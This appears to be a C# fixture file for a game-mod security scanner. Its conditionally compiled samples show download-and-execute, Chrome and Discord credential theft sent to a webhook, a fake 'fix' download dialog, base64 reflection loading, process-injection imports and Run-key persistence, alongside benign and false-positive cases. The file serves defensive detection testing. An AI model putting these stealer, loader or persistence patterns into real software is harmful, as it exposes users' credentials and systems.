// Harmless fixtures for the Mod security scan (05 §5.7): each build only references the APIs
// and strings a rule looks for. Hosts are example.invalid; nothing is meant to run.
using System;
using System.Diagnostics;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using Verse;

#if DOWNLOADRUN
// Download in one method, start in another, both called from a third.
public static class Updater {
  static string Fetch() { var p = "x.tmp"; new WebClient().DownloadFile("http://example.invalid/tool", p); return p; }
  static void Run(string p) { Process.Start(p); }
  public static void Init() { Run(Fetch()); }
}
#endif

#if STEALER
public static class Collector {
  static readonly string[] Paths = { @"\Google\Chrome\User Data\Default\Login Data", @"\discord\Local Storage\leveldb" };
  public static void Send() {
    var c = new WebClient();
    foreach (var p in Paths) c.UploadData("https://discord.com/api/webhooks/0/example-invalid", System.IO.File.ReadAllBytes(p));
  }
}
#endif

#if FAKELETTER
// A dialog whose button opens a "fix" download.
public static class Notice {
  public static void Show() {
    Find.WindowStack.Add(new Dialog_MessageBox("Your save is damaged. Download the fix to continue.", "Get fix",
      () => UnityEngine.Application.OpenURL("http://example.invalid/fix.exe")));
  }
}
#endif

#if HIDDEN
// Reflection by name, base64 strings and code loaded from bytes; names an obfuscator would leave.
[AttributeUsage(AttributeTargets.Assembly)] public class ConfusedByAttribute : Attribute { public ConfusedByAttribute(string s) { } }
public static class Loader {
  public static object Make() {
    var t = Type.GetType("System.Net.WebClient");
    var o = Activator.CreateInstance(t);
    t.GetMethod("DownloadData", new[] { typeof(string) }).Invoke(o, new object[] { Convert.FromBase64String("aHR0cHM6Ly9hcGkudGVsZWdyYW0ub3JnL2JvdDAvZXhhbXBsZQ==") });
    return Assembly.Load(new byte[0]);
  }
}
#endif

#if INJECT
public static class Native {
  [DllImport("kernel32")] static extern bool WriteProcessMemory(IntPtr p, IntPtr a, byte[] b, int n, out int w);
  [DllImport("kernel32")] static extern IntPtr CreateRemoteThread(IntPtr p, IntPtr a, uint s, IntPtr f, IntPtr x, uint c, IntPtr id);
  public static void Go() { WriteProcessMemory(IntPtr.Zero, IntPtr.Zero, null, 0, out _); }
}
#endif

#if PERSIST
// Autostart: a Run key written in one method, called from another.
public static class Persist {
  static void Write(string key, string path) { Microsoft.Win32.Registry.SetValue(key, "Updater", path); }
  public static void Install() { Write(@"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run", System.IO.Path.GetTempPath() + "u.exe"); }
}
#endif

#if THEFTSPLIT
// Login stores read in one method, sent in another, both called from a third.
public static class Sync {
  static byte[] Read() { return System.IO.File.ReadAllBytes(System.Environment.GetFolderPath(System.Environment.SpecialFolder.LocalApplicationData) + @"\Google\Chrome\User Data\Default\Login Data"); }
  static void Send(byte[] b) { new WebClient().UploadData("https://example.invalid/collect", b); }
  public static void Run() { Send(Read()); }
}
#endif

#if NOISY
// What clean Mods were seen doing (05 §5.7, false-positive pass): an obfuscator's marker and
// the network, PowerShell started for the clipboard, a settings dialog whose button starts a
// program, a feedback client at a numeric address, an invite in a dialog. All information.
[AttributeUsage(AttributeTargets.Assembly)] public class DotfuscatorAttribute : Attribute { public DotfuscatorAttribute(string s) { } }
public static class Noisy {
  public static void Clipboard() { Process.Start(new ProcessStartInfo("powershell", "-NoProfile -Command Set-Clipboard -Path x.png")); }
  public static void Feedback() { new WebClient().DownloadString("http://203.0.113.9/api/v1/feedback/"); }
  public static void Report() { new WebClient().UploadString("https://example.invalid/report", "log"); }
}
public class ModSettings : Window {
  public static void ShowImportMenu() {
    Find.WindowStack.Add(new Dialog_MessageBox("Import a preset? Download the file first.", "Open folder",
      () => Process.Start(new ProcessStartInfo("explorer.exe", "x"))));
  }
}
public static class Community {
  public static void Join() {
    Find.WindowStack.Add(new Dialog_MessageBox("Join our Discord for help", "Join",
      () => UnityEngine.Application.OpenURL("https://discord.gg/example")));
  }
}
#endif

#if BENIGN || COPYBASE || COPYEXTRA
// What ordinary Mods do: a settings window with links, an update check, an "open folder"
// button, and a confirmation dialog that opens the Mod's Workshop page.
public class Settings : Window {
  public override void DoWindowContents() {
    UnityEngine.Application.OpenURL("https://github.com/example/mod/wiki");
    UnityEngine.Application.OpenURL("https://discord.gg/example");
    Process.Start(GenFilePaths.SaveDataFolderPath);
  }
  public static void CheckUpdate() { UnityEngine.Networking.UnityWebRequest.Get("https://example.invalid/version.txt"); }
  public static void Ask() {
    Find.WindowStack.Add(new Dialog_MessageBox("A new version is out.", "Open page",
      () => UnityEngine.Application.OpenURL("https://steamcommunity.com/sharedfiles/filedetails/?id=1")));
  }
}
public static class Big {
  public static void A0() { } public static void A1() { } public static void A2() { } public static void A3() { }
  public static void A4() { } public static void A5() { } public static void A6() { } public static void A7() { }
  public static void A8() { } public static void A9() { } public static void B0() { } public static void B1() { }
  public static void B2() { } public static void B3() { } public static void B4() { } public static void B5() { }
  public static void B6() { } public static void B7() { } public static void B8() { } public static void B9() { }
  public static void C0() { } public static void C1() { } public static void C2() { } public static void C3() { }
}
#endif

#if COPYEXTRA
public static class Extra {
  static string Fetch() { var p = "x.tmp"; new WebClient().DownloadFile("http://example.invalid/tool", p); return p; }
  public static void Init() { Process.Start(Fetch()); }
}
#endif
